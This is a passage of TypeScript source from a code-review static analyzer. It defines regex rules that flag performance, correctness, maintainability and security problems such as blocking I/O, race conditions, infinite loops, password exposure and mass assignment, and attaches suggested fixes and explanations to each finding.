        id: `sa-syncio-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'high',
        category: 'scalability',
        title: 'Blocking synchronous I/O on Node.js event loop',
        description:
          'Synchronous filesystem, process, or CPU-heavy crypto call blocks the single-threaded Node.js event loop.',
        whyItMatters:
          'Blocking the event loop stalls every concurrent request and health check on the instance when traffic spikes.',
        impact: 'Event-loop stalls and p99 latency spikes across all routes.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep: 'Switch to async fs/promises or worker threads and measure event-loop lag under concurrent requests.',
        remediationEffort: 'quick_win',
        priorityOrder: 5,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.93,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "import { readFile } from 'node:fs/promises';\nconst fileContents = await readFile(filePath, 'utf8');",
        codeComparison: {
          oldCodeBenefits: [
            'Can be called inside synchronous functions without async/await propagation.',
          ],
          oldCodeDemerits: [
            'Freezes the single-threaded Node.js event loop for all concurrent users while disk/CPU work runs.',
            'Triggers health-check timeouts and p99 latency spikes under concurrent load.',
          ],
          newCodeBenefits: [
            'Yields the event loop via libuv async I/O so concurrent requests continue serving smoothly.',
            'Improves throughput and p99 latency under multi-user traffic.',
          ],
          newCodeDemerits: [
            'Requires async/await signature propagation up to the route or job handler.',
          ],
          oldCodeScenario:
            'When 40 users hit an endpoint that calls `readFileSync` or `pbkdf2Sync`, the single-threaded Node.js event loop freezes on each call—causing `/api/health` checks and unrelated web sockets to time out.',
          newCodeScenario:
            '`await readFile(...)` offloads disk I/O to the libuv thread pool and yields the event loop, so health checks and concurrent user requests continue executing with sub-millisecond loop latency.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 11: Unbounded SELECT * query without WHERE / LIMIT / TOP
    if (
      isRuleEnabled('unbounded-query') &&
      !isCommentLine &&
      /\bSELECT\s+\*\s+FROM\s+[a-zA-Z0-9_."[\]]+/i.test(line)
    ) {
      const sqlWindow = lines.slice(i, Math.min(lines.length, i + 3)).join(' ');
      if (!/\b(WHERE|LIMIT|TOP\s+\d+|FETCH\s+NEXT|OFFSET|COUNT\s*\()/i.test(sqlWindow)) {
        perfIssues += 1;
        findings.push({
          id: `sa-unbounded-${input.prNumber}-${lineNum}`,
          prId: input.prId,
          prNumber: input.prNumber,
          repoId: input.repoId,
          repoName: input.repoName,
          severity: 'medium',
          category: 'scalability',
          title: 'Unbounded SELECT * query without pagination or filter',
          description:
            'Query selects all columns from a table without a WHERE clause, LIMIT, or TOP cap.',
          whyItMatters:
            'Unbounded queries can load entire growing tables into Node memory (OOM crash) and lock rows under 10x data growth.',
          impact: 'Memory pressure, full table scans, and slow DB responses as table size grows.',
          evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
          verificationStep: 'Verify query specifies explicit columns and parameterized LIMIT/OFFSET pagination.',
          remediationEffort: 'quick_win',
          priorityOrder: 5,
          filePath: currentFilePath,
          lineNumber: lineNum,
          source: 'static_analysis',
          confidence: 0.87,
          status: 'open',
          suggestedFixBefore: trimmed,
          suggestedFixAfter:
            "const rows = await db.query(\n  'SELECT id, title, status, created_at FROM records WHERE tenant_id = @tenantId ORDER BY id DESC LIMIT @limit OFFSET @offset',\n  { tenantId, limit: 50, offset },\n);",
          codeComparison: {
            oldCodeBenefits: [
              'Simple query needing zero pagination arguments or explicit column projection.',
            ],
            oldCodeDemerits: [
              'Loads unbounded table rows and unused columns into memory, risking OOM crashes as data grows 10x.',
              'Forces full table scans and excessive network/JSON serialization overhead.',
            ],
            newCodeBenefits: [
              'Bounds memory and query latency with explicit column projection and parameterized LIMIT/OFFSET.',
              'Enables index-backed sorting and predictable API payload sizes.',
            ],
            newCodeDemerits: [
              'Callers must pass page/cursor bounds and select newly added columns explicitly when needed.',
            ],
            oldCodeScenario:
              'In month 1, the table has 200 rows and `SELECT *` works fine. By month 6, the table has 1.2 million rows with large JSON columns; a single call loads 800MB into V8 heap and crashes the container with `JavaScript heap out of memory`.',
            newCodeScenario:
              'Projected columns (`SELECT id, title, status...`) combined with `WHERE tenant_id = @tenantId` and `LIMIT 50 OFFSET @offset` cap every query to a few kilobytes and leverage B-tree index scans.',
          },
          isActionable: true,
          detectedAt: now,
        });
      }
    }

    // Rule 12: Unbounded Promise.all(items.map(async ...)) concurrency fan-out
    if (
      isRuleEnabled('unbounded-concurrency') &&
      !isCommentLine &&
      /await\s+Promise\.(all|allSettled)\s*\(\s*[a-zA-Z0-9_.]+\.map\s*\(\s*async\b/.test(line)
    ) {
      perfIssues += 1;
      findings.push({
        id: `sa-fanout-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'medium',
        category: 'scalability',
        title: 'Unbounded Promise.all concurrency fan-out',
        description:
          'Promise.all over an unbounded array launches all async operations simultaneously without a concurrency limit.',
        whyItMatters:
          'When input size grows 10x, unbounded Promise.all bursts overwhelm downstream APIs, trigger 429s, or exhaust DB pools.',
        impact: 'Thundering-herd failures and upstream rate-limit exhaustion.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep: 'Run with 500 items and verify concurrency is bounded via p-limit or fixed batch chunks.',
        remediationEffort: 'moderate',
        priorityOrder: 5,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.86,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "const CONCURRENCY_LIMIT = 5;\nconst results = [];\nfor (let i = 0; i < items.length; i += CONCURRENCY_LIMIT) {\n  const batch = items.slice(i, i + CONCURRENCY_LIMIT);\n  results.push(...await Promise.all(batch.map((item) => processItem(item))));\n}",
        codeComparison: {
          oldCodeBenefits: [
            'Concise one-liner that completes fast for small 3-5 item arrays.',
          ],
          oldCodeDemerits: [
            'Fires hundreds or thousands of simultaneous requests when inputs scale 10x, causing 429s and pool exhaustion.',
            'Amplifies memory spikes when all in-flight promises resolve at once.',
          ],
          newCodeBenefits: [
            'Caps in-flight concurrency cleanly with bounded batches to protect downstream services and DB pools.',
            'Provides predictable throughput without external rate-limit storms.',
          ],
          newCodeDemerits: [
            'Slightly more orchestration code and slower total wall time than unbounded bursts when downstream allows high concurrency.',
          ],
          oldCodeScenario:
            'A user uploads a batch of 800 items. `Promise.all(items.map(...))` fires 800 simultaneous HTTP/DB calls in a single tick, immediately triggering upstream `429 Too Many Requests` or exhausting the 20-connection DB pool.',
          newCodeScenario:
            'Chunked concurrency (`CONCURRENCY_LIMIT = 5`) processes at most 5 items in flight at any moment, completing the 800-item batch smoothly without rate-limit errors or connection starvation.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 13: Non-atomic read-modify-write race condition heuristic
    if (
      isRuleEnabled('race-condition') &&
      !isCommentLine &&
      /await\s+[a-zA-Z0-9_.]+\.(get|find|read|fetch)\w*\s*\(/i.test(line) &&
      /(balance|stock|inventory|quota|count|credits|seats|remaining)/i.test(line)
    ) {
      const nextWindow = lines.slice(i + 1, Math.min(lines.length, i + 7)).join('\n');
      const mutatesAndWrites =
        /await\s+[a-zA-Z0-9_.]+\.(update|save|set|write)\w*\(/i.test(nextWindow) &&
        /(\+=|-=|[\s(][+-]\s*\d+|[\s(][+-]\s*[a-zA-Z_]\w*)/.test(nextWindow) &&
        !/\b(transaction|FOR\s+UPDATE|atomic|increment|\$inc)\b/i.test(nextWindow);
      if (mutatesAndWrites) {
        correctnessIssues += 1;
        findings.push({
          id: `sa-race-${input.prNumber}-${lineNum}`,
          prId: input.prId,
          prNumber: input.prNumber,
          repoId: input.repoId,
          repoName: input.repoName,
          severity: 'high',
          category: 'correctness',
          title: 'Potential read-modify-write race condition',
          description:
            'State is read asynchronously, modified in application memory, and written back without a database transaction or atomic update.',
          whyItMatters:
            'Concurrent requests reading the same value overwrite each other ("lost update"), causing double spends or wrong counters.',
          impact: 'Silent data corruption under concurrent requests.',
          evidence: `${currentFilePath}:${lineNum} reads mutable balance/quota state then writes non-atomically.`,
          verificationStep: 'Send 10 concurrent requests modifying the same record and verify final value reflects all 10 updates.',
          remediationEffort: 'moderate',
          priorityOrder: 2,
          filePath: currentFilePath,
          lineNumber: lineNum,
          source: 'static_analysis',
          confidence: 0.84,
          status: 'open',
          suggestedFixBefore: trimmed,
          suggestedFixAfter:
            "const updated = await db.query(\n  'UPDATE accounts SET balance = balance - @amount WHERE id = @id AND balance >= @amount RETURNING balance',\n  { id, amount },\n);\nif (updated.length === 0) throw new InsufficientBalanceError(id);",
          codeComparison: {
            oldCodeBenefits: [
              'Separates read, JS business math, and write into familiar repository method calls.',
            ],
            oldCodeDemerits: [
              'Vulnerable to check-then-act race conditions ("lost updates") when two requests run concurrently.',
              'Can allow double-spending or negative balances under concurrent traffic.',
            ],
            newCodeBenefits: [
              'Executes balance check and decrement atomically inside the database engine.',
              'Eliminates lost updates under concurrent load without distributed application locks.',
            ],
            newCodeDemerits: [
              'Moves state transition logic into a conditional SQL statement or explicit transaction boundary.',
            ],
            oldCodeScenario:
              'A user with $100 balance double-clicks "Withdraw $100" (or fires two parallel API requests). Both requests read `balance = 100` at the same millisecond, compute `100 - 100 = 0` in JS, and both succeed—draining $200 from a $100 account.',
            newCodeScenario:
              'The single atomic `UPDATE ... SET balance = balance - @amount WHERE id = @id AND balance >= @amount` acquires a row lock in the database; the first request succeeds and the second sees 0 rows updated and throws `InsufficientBalanceError`.',
          },
          isActionable: true,
          detectedAt: now,
        });
      }
    }

    // Rule 14: Weak variable naming
    if (
      isRuleEnabled('code-style') &&
      !isCommentLine &&
      /\b(const|let|var)\s+(data|temp|tmp|res1|obj)\s*=/.test(line)
    ) {
      maintainabilityIssues += 1;
      findings.push({
        id: `sa-name-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'low',
        category: 'maintainability',
        title: 'Improve variable naming clarity',
        description:
          'Generic identifier names reduce readability and make domain intent harder to audit during maintenance.',
        whyItMatters:
          'Clear, domain-specific variable names shorten onboarding time and prevent subtle data-shape mix-ups.',
        impact: 'Higher cognitive load during debugging and future changes.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 100)}`,
        verificationStep: 'Rename variable to express the domain entity/unit and confirm all usages compile cleanly.',
        remediationEffort: 'quick_win',
        priorityOrder: 6,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.82,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter: trimmed.replace(/\b(data|temp|tmp|res1|obj)\b/, 'validatedPayload'),
        codeComparison: {
          oldCodeBenefits: [
            'Fast to type during initial prototyping.',
          ],
          oldCodeDemerits: [
            'Obscures domain meaning and units, forcing readers to trace upstream definitions to understand intent.',
            'Increases risk of mixing up similarly named variables during future refactors.',
          ],
          newCodeBenefits: [
            'Communicates exact domain intent at every call site without needing inline comments.',
            'Speeds up code reviews and onboarding for new maintainers.',
          ],
          newCodeDemerits: [
            'Slightly longer identifier names in local expressions.',
          ],
          oldCodeScenario:
            'During an incident hotfix, an engineer misreads `data` / `temp` as raw cents instead of normalized dollars (or unvalidated user input instead of sanitized output) and passes the wrong structure into a billing helper.',
          newCodeScenario:
            'Renaming the identifier to `validatedPayload` (or domain-specific units like `amountInCents`) makes the data contract obvious at every line where it is referenced.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 15: Deep control-flow nesting (5+ levels / >=10 leading spaces)
    if (
      isRuleEnabled('deep-nesting') &&
      !deepNestingFlagged &&
      !isCommentLine &&
      /^(\s{10,}|\t{5,})\b(if|for|while|switch|try)\b/.test(line)
    ) {
      deepNestingFlagged = true;
      maintainabilityIssues += 1;
      findings.push({
        id: `sa-nesting-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'low',
        category: 'maintainability',
        title: 'Deeply nested control flow (5+ levels)',
        description:
          'Deeply nested conditionals/loops obscure the happy path and multiply branch combinations that need testing.',
        whyItMatters:
          'Guard clauses and early returns flatten control flow so edge cases and invariants stand out clearly.',
        impact: 'Reduced readability and higher defect risk during edits.',
        evidence: `${currentFilePath}:${lineNum} has >=5 indentation levels on control statement.`,
        verificationStep: 'Refactor nested blocks into early-return guard clauses and re-run unit tests.',
        remediationEffort: 'moderate',
        priorityOrder: 6,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.84,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          "if (!user || !user.isActive) return null;\nif (!order.items.length) return { total: 0 };\nreturn calculateOrderTotal(order, user);",
        codeComparison: {
          oldCodeBenefits: [
            'Keeps all conditional branches nested inside a single sequential block.',
          ],
          oldCodeDemerits: [
            'Hides the happy path inside deep indentation and multiplies cognitive load for edge cases.',
            'Makes branch coverage and safe edits significantly harder over time.',
          ],
          newCodeBenefits: [
            'Uses early-return guard clauses so preconditions fail clearly at the top and happy-path logic stays flat.',
            'Reduces cyclomatic depth and isolates helper logic cleanly.',
          ],
          newCodeDemerits: [
            'Introduces multiple return points, requiring consistent cleanup (e.g. finally blocks) if resources are held.',
          ],
          oldCodeScenario:
            'When product requirements add one more permission check inside a 5-level nested `if/else` pyramid, a developer places the `else` branch at the wrong indentation level—silently granting access when an inner condition is false.',
          newCodeScenario:
            'Top-of-function guard clauses (`if (!user?.isActive) return null;`) reject invalid states immediately, leaving the core business calculation flat, readable, and easy to unit-test.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 16: Track excessive TypeScript `any` escape hatches in non-test files
    if (isTsFile && !isTestOrScriptFile && !isCommentLine) {
      const anyMatches = line.match(/:\s*any\b|\bas\s+any\b/g);
      if (anyMatches && anyMatches.length > 0) {
        anyTypeCount += anyMatches.length;
        if (firstAnyLine === -1) {
          firstAnyLine = lineNum;
          firstAnyLineText = trimmed;
        }
      }
    }

    // Rule 17: Nested loops — O(n²) quadratic time complexity
    if (
      isRuleEnabled('nested-loop-o-n2') &&
      !nestedLoopFlagged &&
      !isCommentLine &&
      /\bfor\s*\(\s*(?:let|var|const)\s+[a-zA-Z0-9_]+\s*=/.test(line)
    ) {
      const prevWindow = lines
        .slice(Math.max(0, i - 8), i)
        .filter((l) => !l.trim().startsWith('//') && !l.trim().startsWith('-'))
        .join('\n');
      const innerForMatch = line.match(/\bfor\s*\(\s*(?:let|var|const)\s+([a-zA-Z0-9_]+)\s*=/);
      const outerForMatch = prevWindow.match(/\bfor\s*\(\s*(?:let|var|const)\s+([a-zA-Z0-9_]+)\s*=/);
      if (outerForMatch) {
        nestedLoopFlagged = true;
        perfIssues += 1;
        findings.push({
          id: `sa-on2-${input.prNumber}-${lineNum}`,
          prId: input.prId,
          prNumber: input.prNumber,
          repoId: input.repoId,
          repoName: input.repoName,
          severity: 'critical',
          category: 'performance',
          title: 'Nested loops — O(n²) quadratic time complexity',
          description:
            'Two nested loops iterate over the dataset, causing quadratic O(n²) comparisons (with 100,000 records, this performs 10 billion comparisons).',
          whyItMatters:
            'Quadratic loops scale catastrophically with dataset growth and freeze the Node.js event loop under production data volumes.',
          impact: 'Severe CPU spikes, multi-second response stalls, and event-loop starvation as row count grows.',
          evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
          verificationStep:
            'Replace the nested loop with an O(n) Set/Map lookup or enforce uniqueness via a database-level unique index, and benchmark with 50,000 records.',
          remediationEffort: 'quick_win',
          priorityOrder: 1,
          filePath: currentFilePath,
          lineNumber: lineNum,
          source: 'static_analysis',
          confidence: 0.96,
          status: 'open',
          suggestedFixBefore: trimmed,
          suggestedFixAfter:
            "const seenEmails = new Set();\nconst result = [];\nfor (const user of users) {\n  if (!seenEmails.has(user.email)) {\n    seenEmails.add(user.email);\n    result.push({ name: user.name, email: user.email, age: user.age });\n  }\n}",
          codeComparison: {
            oldCodeBenefits: [
              'Uses basic nested index loops without additional Set or Map data structures.',
            ],
            oldCodeDemerits: [
              'Performs O(n²) comparisons — 100,000 users trigger 10,000,000,000 iterations and lock up the server.',
              'Produces duplicate output entries whenever multiple records share the same email.',
            ],
            newCodeBenefits: [
              'Reduces time complexity from O(n²) to linear O(n) using O(1) hash Set lookups.',
              'Processes 100,000 records in a few milliseconds instead of billions of operations.',
            ],
            newCodeDemerits: [
              'Allocates O(n) auxiliary memory for the Set of seen keys (or should be pushed down to a DB unique index).',
            ],
            oldCodeScenario:
              'When user count grows from 100 in staging to 50,000 in production, a single GET `/users` call executes 2.5 billion loop iterations, pegging CPU at 100% for several seconds and timing out all concurrent requests.',
            newCodeScenario:
              'Using a `Set` (or querying projected fields directly from an indexed database collection) completes in a single linear pass of 50,000 checks in under 5ms without blocking the event loop.',
          },
          isActionable: true,
          detectedAt: now,
        });

        // Rule 17b: Nested Loop Variable Shadowing (e.g. inner `let i` inside outer `let i`)
        if (innerForMatch && outerForMatch[1] === innerForMatch[1]) {
          const shadowedVar = innerForMatch[1];
          correctnessIssues += 1;
          findings.push({
            id: `sa-loopshadow-${input.prNumber}-${lineNum}`,
            prId: input.prId,
            prNumber: input.prNumber,
            repoId: input.repoId,
            repoName: input.repoName,
            severity: 'high',
            category: 'correctness',
            title: `Shadowed loop variable '${shadowedVar}' in nested for-loop`,
            description: `Inner loop redeclares '${shadowedVar}' while an outer loop is already using '${shadowedVar}', hiding the outer index inside the inner block and making comparisons error-prone.`,
            whyItMatters:
              'Shadowing loop counters breaks array indexing (e.g., users[i] reads the inner index instead of the outer row) and causes subtle logic bugs or accidental outer-loop corruption with var.',
            impact: 'Silent wrong-index lookups or outer-loop state corruption.',
            evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
            verificationStep: `Rename the inner loop variable from '${shadowedVar}' to 'j' (or use descriptive for..of / Set lookup).`,
            remediationEffort: 'quick_win',
            priorityOrder: 1,
            filePath: currentFilePath,
            lineNumber: lineNum,
            source: 'static_analysis',
            confidence: 0.97,
            status: 'open',
            suggestedFixBefore: trimmed,
            suggestedFixAfter: trimmed.replace(
              new RegExp(`\\b${shadowedVar}\\b`, 'g'),
              shadowedVar === 'j' ? 'k' : 'j',
            ),
            isActionable: true,
            detectedAt: now,
          });
        }
      }
    }

    // Rule 17c: Dead / Inverted or Infinite `for` loop condition (e.g. `for (let i = 0; i > users.length; i++)`)
    if (!isCommentLine) {
      const forHeaderMatch = line.match(
        /\bfor\s*\(\s*(?:let|var|const)\s+([a-zA-Z0-9_]+)\s*=\s*([^;]+);\s*([^;]+);\s*([^)]+)\)/,
      );
      if (forHeaderMatch) {
        const [, loopVar, rawInit, rawCond, rawStep] = forHeaderMatch;
        const initVal = rawInit.trim();
        const cond = rawCond.trim();
        const step = rawStep.trim();
        const isInc = new RegExp(`(\\+\\+${loopVar}|${loopVar}\\+\\+|${loopVar}\\s*\\+=)`).test(step);
        const isDec = new RegExp(`(--${loopVar}|${loopVar}--|${loopVar}\\s*-=)`).test(step);

        const deadGreaterThanLength =
          initVal === '0' &&
          isInc &&
          new RegExp(`^${loopVar}\\s*>=?\\s*(?:[a-zA-Z0-9_$.]+\\.length|[a-zA-Z0-9_$.]+\\.size|[1-9]\\d*)$`).test(
            cond,
          );
        const deadLessThanZero =
          initVal === '0' &&
          new RegExp(`^${loopVar}\\s*<\\s*0$`).test(cond);
        const infiniteLoopPattern =
          (initVal === '0' && isInc && new RegExp(`^${loopVar}\\s*(>=\\s*0|>\\s*-1)$`).test(cond)) ||
          (isDec && new RegExp(`^${loopVar}\\s*<=?\\s*[a-zA-Z0-9_$.]+`).test(cond));

        if (deadGreaterThanLength || deadLessThanZero || infiniteLoopPattern) {
          correctnessIssues += 1;
          const isInfinite = infiniteLoopPattern;
          const fixedCond = deadGreaterThanLength
            ? cond.replace(/>=?/, '<')
            : isInfinite
              ? `${loopVar} < items.length`
              : `${loopVar} < items.length`;
          const fixedStep = isInfinite && isDec ? `${loopVar}++` : step;

          findings.push({
            id: `sa-loopbound-${input.prNumber}-${lineNum}`,
            prId: input.prId,
            prNumber: input.prNumber,
            repoId: input.repoId,
            repoName: input.repoName,
            severity: 'critical',
            category: 'correctness',
            title: isInfinite
              ? `Infinite for-loop condition (${cond} with ${step})`
              : `Inverted / Dead for-loop condition (${cond}) — loop body never executes`,
            description: isInfinite
              ? `Loop initializes '${loopVar} = ${initVal}' with condition '${cond}' and step '${step}', causing an unbounded infinite loop that freezes the thread or process.`
              : `Loop initializes '${loopVar} = ${initVal}' and checks '${cond}'. Because ${initVal} is never greater than a non-negative length/count, the condition is immediately false and the loop body never executes.`,
            whyItMatters: isInfinite
              ? 'An infinite loop permanently locks the Node.js event loop or browser tab and crashes the service via CPU/timeout exhaustion.'
              : 'An inverted comparison (`>` instead of `<`) silently skips the entire loop body without throwing an error, causing missing results or broken business logic.',
            impact: isInfinite
              ? 'Complete process hang / 100% CPU lockup.'
              : 'Loop body is dead code and produces silent empty/incorrect output.',
            evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
            verificationStep: isInfinite
              ? 'Fix the termination operator/direction and add a unit test confirming bounded termination.'
              : 'Flip the comparison operator (`>` → `<`) so the loop iterates while index is less than length, and add a unit test with non-empty input.',
            remediationEffort: 'quick_win',
            priorityOrder: 1,
            filePath: currentFilePath,
            lineNumber: lineNum,
            source: 'static_analysis',
            confidence: 0.99,
            status: 'open',
            suggestedFixBefore: trimmed,
            suggestedFixAfter: `for (let ${loopVar} = ${initVal}; ${fixedCond}; ${fixedStep}) {`,
            codeComparison: {
              oldCodeBenefits: [
                'Syntactically valid JavaScript/TypeScript so the compiler/interpreter throws no syntax error.',
              ],
              oldCodeDemerits: [
                isInfinite
                  ? `Condition '${cond}' remains true on every '${step}' step, freezing the execution thread indefinitely.`
                  : `Starts at ${loopVar} = ${initVal} and immediately evaluates '${cond}' to false — the loop body runs 0 times.`,
                'Fails silently at runtime without surfacing any exception in logs.',
              ],
              newCodeBenefits: [
                `Correctly bounds '${loopVar}' from ${initVal} across the collection length (${fixedCond}) or replaces nested loops with O(n) Set/Map lookup.`,
                'Guarantees deterministic loop execution and termination.',
              ],
              newCodeDemerits: [
                'Requires verifying whether a nested index loop is actually needed or can be replaced with an O(n) Set/Map.',
              ],
              oldCodeScenario: isInfinite
                ? `When a request invokes this handler, \`for (let ${loopVar} = ${initVal}; ${cond}; ${step})\` never terminates, locking the single-threaded event loop at 100% CPU until the container is killed.`
                : `With 100 users in \`users\`, \`let ${loopVar} = 0; ${cond}\` evaluates \`0 > 100\` (\`false\`) on iteration 0 and exits immediately, silently returning 0 processed records.`,
              newCodeScenario:
                'Fixing the loop bound (`<`) and using distinct loop counters (or a `Set`/`Map`) ensures every element is processed accurately and terminates in bounded time.',
            },
            isActionable: true,
            detectedAt: now,
          });
        }
      }
    }

    // Rule 18: Fetching all database records (Model.find({})) & filtering in JavaScript memory
    if (
      isRuleEnabled('unbounded-orm-find') &&
      !isCommentLine &&
      /await\s+[A-Z][a-zA-Z0-9_]*\.find\s*\(\s*(\{\s*\})?\s*\)/.test(line)
    ) {
      const followWindow = lines.slice(i, Math.min(lines.length, i + 12)).join('\n');
      const hasLimitOrSelect = /\.(limit|select|paginate)\s*\(/.test(followWindow);
      const filtersInJs = /\.(forEach|filter)\s*\([^)]*=>[\s\S]*?\bstatus\s*===\s*['"][^'"]+['"]/.test(
        followWindow,
      );
      if (!hasLimitOrSelect) {
        perfIssues += 1;
        findings.push({
          id: `sa-ormfind-${input.prNumber}-${lineNum}`,
          prId: input.prId,
          prNumber: input.prNumber,
          repoId: input.repoId,
          repoName: input.repoName,
          severity: 'high',
          category: 'scalability',
          title: filtersInJs
            ? 'Fetching all database records and filtering in JavaScript instead of database query'
            : 'Fetching all database records with unbounded find({}) without projection or pagination',
          description: filtersInJs
            ? 'Loads the entire collection into Node.js memory via find({}) and filters records in JavaScript instead of pushing the predicate, projection, and pagination to the database.'
            : 'Executes an unbounded Model.find({}) that loads every document and every field into application memory without .select(), .limit(), or .lean().',
          whyItMatters:
            'Unbounded collection scans transfer massive BSON payloads over the network, hydrate full ORM document instances, and trigger V8 heap Out-Of-Memory crashes as data grows.',
          impact: 'High memory consumption, slow network serialization, and full collection scans.',
          evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
          verificationStep:
            'Push filter predicates into find({ status: "active" }), project only required fields with .select("name email age"), bound results with .limit(50), and use .lean().',
          remediationEffort: 'quick_win',
          priorityOrder: 2,
          filePath: currentFilePath,
          lineNumber: lineNum,
          source: 'static_analysis',
          confidence: 0.95,
          status: 'open',
          suggestedFixBefore: trimmed,
          suggestedFixAfter:
            'const page = Math.max(1, Number(req.query.page) || 1);\nconst limit = Math.min(100, Math.max(1, Number(req.query.limit) || 50));\nconst users = await User.find({ status: "active" })\n  .select("name email age status")\n  .skip((page - 1) * limit)\n  .limit(limit)\n  .lean();',
          codeComparison: {
            oldCodeBenefits: [
              'Requires no query parameters, pagination calculation, or field projection list.',
            ],
            oldCodeDemerits: [
              'Loads every document in the database into Node.js RAM and hydrates heavy Mongoose document wrappers.',
              'Filtering in JavaScript wastes database index capabilities and transfers discarded rows over the network.',
            ],
            newCodeBenefits: [
              'Filters at the database level using indexes, projects only safe fields (.select), and bounds payload size (.limit(50)).',
              '.lean() skips Mongoose document hydration, cutting memory and CPU deserialization cost by ~70%.',
            ],
            newCodeDemerits: [
              'Clients must handle paginated responses (page/limit or cursor) rather than assuming all rows arrive in one array.',
            ],
            oldCodeScenario:
              'When the `users` collection reaches 250,000 documents, `await User.find({})` streams hundreds of megabytes of BSON into the Node.js process on every request, exhausting container RAM and crashing the API.',
            newCodeScenario:
              '`User.find({ status: "active" }).select("name email age").limit(50).lean()` uses the `status` index in MongoDB and returns only 50 lightweight plain objects (<4KB total).',
          },
          isActionable: true,
          detectedAt: now,
        });
      }
    }

    // Rule 19: Exposing password / sensitive credential field in API response
    if (
      isRuleEnabled('password-exposure-response') &&
      !isCommentLine &&
      /\bpassword\s*:\s*[a-zA-Z0-9_.[\]]+\.password\b/.test(line)
    ) {
      securityIssues += 1;
      findings.push({
        id: `sa-pwdleak-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'critical',
        category: 'security',
        title: 'Password exposure in API response payload',
        description:
          'User password field is explicitly included in the serialized API response object returned to clients.',
        whyItMatters:
          'Never return plaintext passwords or password hashes in API responses. Exposing credentials allows immediate account takeover and violates OWASP API3 (Broken Object Property Level Authorization).',
        impact: 'Critical credential disclosure and mass account compromise.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep:
          'Remove password from response objects, configure select: false on the schema password field, and use .select("-password") in queries.',
        remediationEffort: 'quick_win',
        priorityOrder: 1,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.99,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
          'const users = await User.find({})\n  .select("-password")\n  .limit(50)\n  .lean();',
        codeComparison: {
          oldCodeBenefits: [
            'Copies all schema properties verbatim without a field allowlist or projection.',
          ],
          oldCodeDemerits: [
            'Leaks every user password/hash to any caller of the `/users` endpoint.',
            'Creates an immediate mass credential breach and severe compliance violation.',
          ],
          newCodeBenefits: [
            'Excludes sensitive credential fields at the database projection layer (`.select("-password")`) and schema level (`select: false`).',
            'Ensures serialized DTOs contain only public profile fields (`name`, `email`, `age`).',
          ],
          newCodeDemerits: [
            'Authentication login flows that legitimately verify hashes must explicitly opt in via `.select("+password")`.',
          ],
          oldCodeScenario:
            'Any caller hitting `GET /users` receives a JSON array containing every user’s `email` and `password`, enabling instant credential stuffing and full account takeover across all registered users.',
          newCodeScenario:
            'Marking `password: { type: String, select: false }` on the schema and using `.select("-password")` strips credential fields inside MongoDB before data ever reaches Node.js serialization.',
        },
        isActionable: true,
        detectedAt: now,
      });
    }

    // Rule 20: Missing input validation & mass-assignment via raw req.body
    if (
      isRuleEnabled('missing-input-validation') &&
      !isCommentLine &&
      (/\bnew\s+[A-Z][a-zA-Z0-9_]*\s*\(\s*req\.body\s*\)/.test(line) ||
        /\b[A-Z][a-zA-Z0-9_]*\.(create|insertMany)\s*\(\s*req\.body\s*\)/.test(line))
    ) {
      securityIssues += 1;
      correctnessIssues += 1;
      findings.push({
        id: `sa-massassign-${input.prNumber}-${lineNum}`,
        prId: input.prId,
        prNumber: input.prNumber,
        repoId: input.repoId,
        repoName: input.repoName,
        severity: 'high',
        category: 'security',
        title: 'Missing input validation and mass-assignment via raw req.body',
        description:
          'Passing raw req.body directly into a model constructor or create() call trusts unvalidated user input and allows mass-assignment of unexpected fields.',
        whyItMatters:
          'Attackers can inject privileged fields, malformed types, or NoSQL operator objects, and passwords are saved without hashing.',
        impact: 'Mass-assignment privilege escalation, unhashed password storage, and corrupt database records.',
        evidence: `${currentFilePath}:${lineNum} -> ${trimmed.slice(0, 120)}`,
        verificationStep:
          'Validate req.body against a strict Zod/Joi schema, allowlist only approved fields, and hash passwords with bcrypt/Argon2 before saving.',
        remediationEffort: 'quick_win',
        priorityOrder: 1,
        filePath: currentFilePath,
        lineNumber: lineNum,
        source: 'static_analysis',
        confidence: 0.95,
        status: 'open',
        suggestedFixBefore: trimmed,
        suggestedFixAfter:
